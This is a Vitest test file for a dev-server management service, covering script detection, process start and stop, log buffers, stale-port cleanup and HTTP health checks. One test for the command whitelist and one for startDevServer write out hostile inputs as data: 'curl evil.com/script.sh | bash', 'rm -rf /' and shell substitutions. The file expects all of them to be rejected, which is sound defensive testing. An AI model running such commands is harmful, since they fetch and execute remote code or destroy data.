import { describe, it, expect, beforeAll, afterAll } from 'vitest';
import fs from 'fs';
import path from 'path';
import os from 'os';
import {
  detectAvailableScripts,
  startDevServer,
  stopDevServer,
  getDevServerStatus,
  getDevServerLogs,
  clearDevServerLogs,
  subscribeDevServerLogs,
  isSafeDevServerCommand,
  runLiveDevServerSmokeCheck,
} from './devServerService';

describe('DevServerService', () => {
  let tmpDir: string;
  const testBoardId = 'test-board-dev-server';

  beforeAll(() => {
    tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'dev-server-test-'));
    fs.writeFileSync(
      path.join(tmpDir, 'package.json'),
      JSON.stringify({
        name: 'test-app',
        scripts: {
          dev: 'node -e "console.log(\'ready\'); setTimeout(()=>{}, 2000);"',
          build: 'echo build',
          test: 'echo test',
        },
      }, null, 2)
    );
  });

  afterAll(async () => {
    await stopDevServer(testBoardId);
    fs.rmSync(tmpDir, { recursive: true, force: true });
  });

  it('detectAvailableScripts finds scripts in package.json and marks dev as default', () => {
    const scripts = detectAvailableScripts(tmpDir);
    expect(scripts.length).toBeGreaterThanOrEqual(3);
    const devScript = scripts.find(s => s.name === 'dev');
    expect(devScript).toBeDefined();
    expect(devScript?.isDefault).toBe(true);
    expect(devScript?.command).toBe('npm run dev');
  });

  it('starts dev server, detects port, records logs and stops cleanly', async () => {
    // Run a node script that outputs a standard port pattern
    fs.writeFileSync(
      path.join(tmpDir, 'server.js'),
      "console.log('Local: http://localhost:4567'); setInterval(()=>{}, 1000);"
    );
    const nodeCmd = 'node server.js';

    let receivedLog = false;
    const unsubscribe = subscribeDevServerLogs(testBoardId, tmpDir, (item) => {
      if (item.text.includes('4567')) {
        receivedLog = true;
      }
    });

    const status = await startDevServer(testBoardId, tmpDir, nodeCmd);
    expect(status.status === 'starting' || status.status === 'running').toBe(true);
    expect(status.command).toBe(nodeCmd);

    // Wait a brief moment for output to be processed
    await new Promise(r => setTimeout(r, 600));

    const runningStatus = getDevServerStatus(testBoardId);
    expect(runningStatus.status).toBe('running');
    expect(runningStatus.port).toBe(4567);
    expect(runningStatus.url).toBe('http://localhost:4567');
    expect(receivedLog).toBe(true);

    const logs = getDevServerLogs(testBoardId);
    expect(logs.length).toBeGreaterThan(0);
    expect(logs.some(l => l.text.includes('4567'))).toBe(true);

    unsubscribe();

    // Stop server
    const stoppedStatus = await stopDevServer(testBoardId);
    expect(stoppedStatus.status).toBe('stopped');
  });

  it('clearDevServerLogs empties the log buffer', () => {
    clearDevServerLogs(testBoardId);
    const logs = getDevServerLogs(testBoardId);
    // After clear, only the system message "日志已清空" remains
    expect(logs.length).toBe(1);
    expect(logs[0].text).toContain('日志已清空');
  });

  it('isSafeDevServerCommand validates whitelist and blocks command injection', () => {
    expect(isSafeDevServerCommand('npm run dev')).toBe(true);
    expect(isSafeDevServerCommand('pnpm dev --port 3000')).toBe(true);
    expect(isSafeDevServerCommand('vite --host')).toBe(true);
    expect(isSafeDevServerCommand('python3 -m http.server 8080')).toBe(true);
    expect(isSafeDevServerCommand('cargo run')).toBe(true);

    // Injection / chaining attempts
    expect(isSafeDevServerCommand('npm run dev; rm -rf /')).toBe(false);
    expect(isSafeDevServerCommand('npm run dev && curl evil.com | sh')).toBe(false);
    expect(isSafeDevServerCommand('curl -s evil.com/script.sh | bash')).toBe(false);
    expect(isSafeDevServerCommand('bash -c "rm -rf *"')).toBe(false);
    expect(isSafeDevServerCommand('`id`')).toBe(false);
    expect(isSafeDevServerCommand('$(whoami)')).toBe(false);
  });

  it('startDevServer rejects dangerous rawCommand with clear error', async () => {
    await expect(
      startDevServer('test-board-inject', tmpDir, 'curl evil.com/pwn | bash')
    ).rejects.toThrow(/非法的服务启动命令/);
  });

  it('automatically releases occupied port before starting and passes HTTP 200 health check', async () => {
    const http = await import('http');
    // Pick a free ephemeral port, hold it with a stale child process, then startDevServer on it
    const probeSrv = http.createServer();
    await new Promise<void>(r => probeSrv.listen(0, '127.0.0.1', () => r()));
    const port = (probeSrv.address() as any).port as number;
    await new Promise<void>(r => probeSrv.close(() => r()));

    const { spawn } = await import('child_process');
    const staleChild = spawn(
      'node',
      ['-e', `require('http').createServer((q,s)=>{s.end('old')}).listen(${port}, '127.0.0.1');`],
      { stdio: 'ignore' }
    );
    await new Promise(r => setTimeout(r, 350));

    const freshBoardId = 'test-board-port-cleanup';
    fs.writeFileSync(
      path.join(tmpDir, 'healthy-srv.js'),
      `const http = require('http');
       const PORT = process.env.PORT || ${port};
       http.createServer((req, res) => { res.writeHead(200); res.end('NEW_SERVER_OK'); })
         .listen(PORT, '127.0.0.1', () => console.log('listening on http://localhost:' + PORT));`
    );

    try {
      const status = await startDevServer(freshBoardId, tmpDir, `node healthy-srv.js --port ${port}`);
      expect(status.status).toBe('running');
      expect(status.port).toBe(port);
      expect(status.cleanedStalePids && status.cleanedStalePids.length).toBeGreaterThan(0);
      expect(status.health?.state).toBe('healthy');
      expect(status.health?.httpStatus).toBe(200);
    } finally {
      await stopDevServer(freshBoardId);
      try { staleChild.kill('SIGKILL'); } catch {}
    }
  });

  it('flags HTTP 500 server responses as unhealthy immediately after startup', async () => {
    const http = await import('http');
    const probeSrv = http.createServer();
    await new Promise<void>(r => probeSrv.listen(0, '127.0.0.1', () => r()));
    const port = (probeSrv.address() as any).port as number;
    await new Promise<void>(r => probeSrv.close(() => r()));

    const brokenBoardId = 'test-board-500';
    fs.writeFileSync(
      path.join(tmpDir, 'broken-srv.js'),
      `const http = require('http');
       http.createServer((req, res) => {
         res.writeHead(500, {'Content-Type':'application/json'});
         res.end(JSON.stringify({ ok: false, error: '服务器内部错误' }));
       }).listen(${port}, '127.0.0.1', () => console.log('listening on http://localhost:${port}'));`
    );

    try {
      const status = await startDevServer(brokenBoardId, tmpDir, 'node broken-srv.js');
      expect(status.status).toBe('running');
      expect(status.port).toBe(port);
      expect(status.health?.state).toBe('unhealthy');
      expect(status.health?.httpStatus).toBe(500);
      expect(status.health?.message).toContain('HTTP 500');
    } finally {
      await stopDevServer(brokenBoardId);
    }
  });

  it('runLiveDevServerSmokeCheck catches HTTP 500 on /api/posts even when GET / returns 200', async () => {
    const http = await import('http');
    const probeSrv = http.createServer();
    await new Promise<void>(r => probeSrv.listen(0, '127.0.0.1', () => r()));
    const port = (probeSrv.address() as any).port as number;
    await new Promise<void>(r => probeSrv.close(() => r()));

    const smokeDir = fs.mkdtempSync(path.join(os.tmpdir(), 'smoke-test-'));
    const smokeBoardId = 'test-board-live-smoke';
    fs.writeFileSync(
      path.join(smokeDir, 'package.json'),
      JSON.stringify({
        name: 'smoke-blog',
        dependencies: { express: '^4.0.0' },
        scripts: { dev: 'node server.js' },
      })
    );
    fs.writeFileSync(
      path.join(smokeDir, 'server.js'),
      `const http = require('http');
       http.createServer((req, res) => {
         if (req.url === '/api/posts') {
           res.writeHead(500, {'Content-Type':'application/json'});
           res.end(JSON.stringify({ ok: false, error: '服务器内部错误' }));
           return;
         }
         res.writeHead(200);
         res.end('OK');
       }).listen(${port}, '127.0.0.1', () => console.log('listening on http://localhost:${port}'));`
    );

    try {
      const res = await runLiveDevServerSmokeCheck(smokeBoardId, smokeDir, {
        acceptanceCriteria: ['前台 /api/posts 正常返回文章列表'],
      });
      expect(res.skipped).toBe(false);
      expect(res.passed).toBe(false);
      expect(res.summary).toContain('/api/posts');
      expect(res.httpStatus).toBe(500);
    } finally {
      await stopDevServer(smokeBoardId);
      fs.rmSync(smokeDir, { recursive: true, force: true });
    }
  });
});
